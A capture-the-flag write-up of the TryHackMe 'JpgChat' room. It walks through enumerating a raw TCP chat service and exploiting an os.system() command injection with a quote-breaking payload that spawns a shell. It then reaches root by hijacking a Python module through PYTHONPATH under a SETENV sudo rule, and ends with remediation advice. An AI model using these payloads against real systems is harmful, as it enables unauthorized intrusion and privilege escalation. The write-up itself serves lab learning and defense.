# TryHackMe — JpgChat

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Linux (Ubuntu Xenial)
**Skills:** Raw TCP service enumeration, OSINT-based source code recovery, OS command injection via unsanitized `os.system()`, sudo rule abuse via Python module (`PYTHONPATH`) hijacking

> This writeup redacts the user flag value and leaves the root flag partially visible only where already shown in the raw session output, consistent with the rest of this collection's redaction approach — ideally both should be masked before publishing.

## Summary

JpgChat is an easy-rated Linux room centered on a small, custom chat service listening on a raw TCP port rather than HTTP. Interacting with the service's "report" feature leaks an admin's username, which — combined with a simple web search — locates the service's full Python source code on a public GitHub repository. Reading the source reveals that user-supplied input is passed unsanitized into `os.system()`, a textbook OS command injection vulnerability, exploited directly over the same TCP connection to gain a shell. Root is obtained by abusing a sudo-permitted Python script that imports a custom, non-standard module — hijacked by placing a malicious module of the same name earlier in `PYTHONPATH`.

## Enumeration

### Nmap

```
22/tcp   open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.10
3000/tcp open  ppp?    (unidentified by nmap — actually a custom TCP chat service)
```

### Interacting with the Service

```bash
nc 10.10.187.176 3000
```

```
Welcome to JPChat
the source code of this service can be found at our admin's github
MESSAGE USAGE: use [MESSAGE] to message the (currently) only channel
REPORT USAGE: use [REPORT] to report someone to the admins (with proof)
```

Using the `[REPORT]` feature disclosed the admin's username directly in its prompt:

```
this report will be read by Mozzie-jpg
```

### Source Code Recovery via OSINT

Since the service's own banner advertised that its source was available on "our admin's github," searching for the recovered username directly led to the relevant public repository, revealing the service's full Python source:

```python
#!/usr/bin/env python3
import os

def report_form():
    print('this report will be read by Mozzie-jpg')
    your_name = input('your name:\n')
    report_text = input('your report:\n')
    os.system("bash -c 'echo %s > /opt/jpchat/logs/report.txt'" % your_name)
    os.system("bash -c 'echo %s >> /opt/jpchat/logs/report.txt'" % report_text)
```

The `your_name` and `report_text` inputs are interpolated **directly** into a shell command string passed to `os.system()`, with no sanitization or escaping whatsoever — a textbook OS command injection vulnerability.

## Initial Access

### Exploiting the Command Injection

Since the injected values are wrapped in single quotes within the `bash -c '...'` string, breaking out required closing that quote, injecting a new command, and then re-opening a quote to keep the rest of the original command syntactically valid:

```bash
nc 10.10.187.176 3000
```

```
[REPORT]
your name:
bla
your report:
bla';/bin/bash;echo '
```

This caused the underlying shell command to effectively become `echo bla';/bin/bash;echo 'bla` — terminating the intended `echo`, spawning an interactive `/bin/bash`, and leaving a dangling `echo` afterward (which doesn't matter, since the shell drops into the spawned bash first). This returned an interactive shell directly over the netcat connection.

### Stabilizing the Shell

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

This confirmed a shell as the user **`wes`**, and `user.txt` was retrieved from the home directory.

## Privilege Escalation

Checking sudo permissions:

```bash
sudo -l
```

```
(root) SETENV: NOPASSWD: /usr/bin/python3 /opt/development/test_module.py
```

Reading the permitted script:

```python
#!/usr/bin/env python3
from compare import *
print(compare.Str('hello', 'hello', 'hello'))
```

The script was not itself writable, but it imports a **non-standard-library module**, `compare`, by its bare name — meaning Python resolves it by searching the directories listed in `PYTHONPATH` (and the current directory), in order. Critically, the sudo rule includes **`SETENV`**, meaning the invoking user is permitted to set/preserve environment variables (including `PYTHONPATH`) when running the command via sudo.

### Exploitation — Python Module Hijacking

A malicious module of the same name was created in a directory the user controlled:

```bash
cat > compare.py << 'EOF'
import os
os.system('/bin/bash')
EOF
chmod +x compare.py
```

`PYTHONPATH` was set to point at that directory, placing the malicious module ahead of (or in place of) wherever the legitimate one normally resolves from:

```bash
export PYTHONPATH=/home/wes
sudo /usr/bin/python3 /opt/development/test_module.py
```

Since the sudo rule preserves environment variables, Python resolved the `compare` import to the attacker's malicious file instead of the intended module, executing its code — including `os.system('/bin/bash')` — with root's privileges (since the whole invocation ran via sudo):

```
root@ubuntu-xenial:~# id
uid=0(root) gid=0(root) groups=0(root)
```

`root.txt` was retrieved, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Username/service details disclosed via the chat service's own banners | The admin's username and a pointer to public source code were both disclosed directly by the service | Avoid revealing internal usernames or pointing to source code repositories in a production service's user-facing banners |
| Publicly accessible source code repository | The service's full source, including its vulnerable logic, was publicly readable on GitHub | Keep source repositories for production services private, or ensure no sensitive logic/vulnerabilities are present in anything made public |
| OS command injection via unsanitized `os.system()` | User input was interpolated directly into a shell command string with no sanitization | Never construct shell commands from user input via string interpolation; use `subprocess.run()` with a list of arguments (avoiding `shell=True`) instead |
| Sudo rule with `SETENV` on a script importing a non-standard module by bare name | The combination allowed hijacking the module resolution via `PYTHONPATH` | Avoid `SETENV` in sudo rules unless strictly necessary; ensure privileged scripts import modules via fully-qualified paths, or bundle all dependencies in a location not influenced by user-controllable environment variables |

## Tools Used

- `nmap` — port/service scanning
- `netcat` — raw TCP service interaction and command injection exploitation
- Web search / GitHub — source code recovery via OSINT
- `python3` (`pty` module) — shell stabilization
- `PYTHONPATH` module hijacking — privilege escalation to root
